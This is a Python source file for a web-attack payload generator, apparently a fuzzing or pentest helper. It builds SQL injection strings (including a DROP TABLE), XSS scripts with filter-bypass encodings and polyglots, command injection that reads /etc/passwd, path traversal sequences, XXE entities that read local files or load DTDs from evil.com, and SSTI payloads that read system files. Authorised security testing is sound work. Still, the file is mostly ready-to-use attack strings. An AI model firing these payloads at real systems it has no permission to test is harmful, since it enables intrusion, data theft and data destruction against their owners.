import random
import string
from urllib.parse import quote, unquote
import base64
import hashlib

class PayloadGenerator:
    """Advanced payload generation system for custom testing"""
    
    def __init__(self):
        self.payloads = {
            'sql_injection': [],
            'xss': [],
            'command_injection': [],
            'lfi': [],
            'xxe': [],
            'ssti': [],
        }
        self._generate_payloads()
    
    def _generate_payloads(self):
        """Generate various payload types"""
        self._generate_sql_payloads()
        self._generate_xss_payloads()
        self._generate_command_payloads()
        self._generate_lfi_payloads()
        self._generate_xxe_payloads()
        self._generate_ssti_payloads()
    
    def _generate_sql_payloads(self):
        """Generate SQL injection payloads"""
        base_payloads = [
            "' OR '1'='1",
            "' UNION SELECT NULL",
            "'; DROP TABLE users",
            "' OR 1=1",
            "admin'--",
            "' OR 'x'='x",
            "') OR ('1'='1",
            "' AND 1=2 UNION SELECT",
        ]
        
        # Add encoded versions
        for payload in base_payloads:
            self.payloads['sql_injection'].append(payload)
            self.payloads['sql_injection'].append(quote(payload))
            self.payloads['sql_injection'].append(self._double_encode(payload))
    
    def _generate_xss_payloads(self):
        """Generate XSS payloads"""
        base_payloads = [
            '<script>alert("XSS")</script>',
            '"><script>alert(1)</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert("XSS")>',
            'javascript:alert("XSS")',
            '<iframe src="javascript:alert(\'XSS\')">',
            '<body onload=alert("XSS")>',
        ]
        
        # Add various encodings and bypasses
        for payload in base_payloads:
            self.payloads['xss'].append(payload)
            self.payloads['xss'].append(self._html_encode(payload))
            self.payloads['xss'].append(self._url_encode(payload))
            self.payloads['xss'].append(self._generate_xss_bypass(payload))
    
    def _generate_command_payloads(self):
        """Generate command injection payloads"""
        commands = ['ls', 'whoami', 'id', 'cat /etc/passwd', 'dir', 'type con']
        separators = [';', '|', '&', '&&', '||', '`', '$()']
        
        for cmd in commands:
            for sep in separators:
                payload = f"{sep} {cmd}"
                self.payloads['command_injection'].append(payload)
                self.payloads['command_injection'].append(quote(payload))
    
    def _generate_lfi_payloads(self):
        """Generate Local File Inclusion payloads"""
        files = ['/etc/passwd', '/etc/hosts', 'C:\\Windows\\System32\\drivers\\etc\\hosts']
        traversals = ['../', '..\\', '..../', '....\\']
        
        for file in files:
            # Direct access
            self.payloads['lfi'].append(file)
            
            # With traversal
            for traversal in traversals:
                for depth in range(1, 8):
                    payload = traversal * depth + file.lstrip('/')
                    self.payloads['lfi'].append(payload)
                    self.payloads['lfi'].append(quote(payload))
    
    def _generate_xxe_payloads(self):
        """Generate XXE payloads"""
        xxe_templates = [
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>''',
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'http://evil.com/evil.xml'>]><root>&test;</root>''',
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % dtd SYSTEM "http://evil.com/evil.dtd"> %dtd;]><root></root>''',
        ]
        
        self.payloads['xxe'].extend(xxe_templates)
    
    def _generate_ssti_payloads(self):
        """Generate SSTI payloads"""
        ssti_templates = [
            '{{7*7}}',
            '${7*7}',
            '<%=7*7%>',
            '#{7*7}',
            '{{config}}',
            '{{request}}',
            '${T(java.lang.System).getProperty("user.name")}',
            '{{"".__class__.__mro__[2].__subclasses__()[40]("/etc/passwd").read()}}',
        ]
        
        self.payloads['ssti'].extend(ssti_templates)
    
    def generate_custom_payload(self, payload_type, target_param=None):
        """Generate a custom payload based on type and context"""
        if payload_type not in self.payloads:
            return None
        
        base_payload = random.choice(self.payloads[payload_type])
        
        # Add randomization
        if target_param:
            # Context-aware payload modification
            if 'id' in target_param.lower():
                base_payload = self._modify_for_numeric_context(base_payload)
            elif 'email' in target_param.lower():
                base_payload = self._modify_for_email_context(base_payload)
        
        return base_payload
    
    def generate_polyglot_payload(self):
        """Generate polyglot payloads that work across multiple contexts"""
        polyglots = [
            '''jaVasCript:/*-/*`/*\\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e''',
            '''javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html \" onmouseover=/*&lt;svg/*/onload=alert()//>''',
            ''''">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\\></|\\><plaintext/onmouseover=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->"></script><script>alert(1)</script>"><img/id="confirm&lpar;1)"/alt="/"src="/"onerror=eval(id)>'"><img src="http://www.shellypalmer.com/wp-content/images/2015/07/hacked-compressor.jpg">''',
        ]
        
        return random.choice(polyglots)
    
    def _html_encode(self, payload):
        """HTML encode payload"""
        return payload.replace('<', '&lt;').replace('>', '&gt;').replace('"', '&quot;')
    
    def _url_encode(self, payload):
        """URL encode payload"""
        return quote(payload)
    
    def _double_encode(self, payload):
        """Double URL encode payload"""
        return quote(quote(payload))
    
    def _generate_xss_bypass(self, payload):
        """Generate XSS filter bypass variants"""
        bypasses = [
            payload.replace('script', 'ScRiPt'),
            payload.replace('alert', 'confirm'),
            payload.replace('(', '\\x28').replace(')', '\\x29'),
            payload.replace(' ', '/**/'),
        ]
        return random.choice(bypasses)
    
    def _modify_for_numeric_context(self, payload):
        """Modify payload for numeric parameter contexts"""
        if payload.startswith("'"):
            return payload[1:]  # Remove leading quote
        return payload
    
    def _modify_for_email_context(self, payload):
        """Modify payload for email parameter contexts"""
        return f"test@example.com{payload}"
    
    def get_payloads_by_type(self, payload_type):
        """Get all payloads of a specific type"""
        return self.payloads.get(payload_type, [])
    
    def get_random_payload(self, payload_type):
        """Get a random payload of specified type"""
        payloads = self.get_payloads_by_type(payload_type)
        return random.choice(payloads) if payloads else None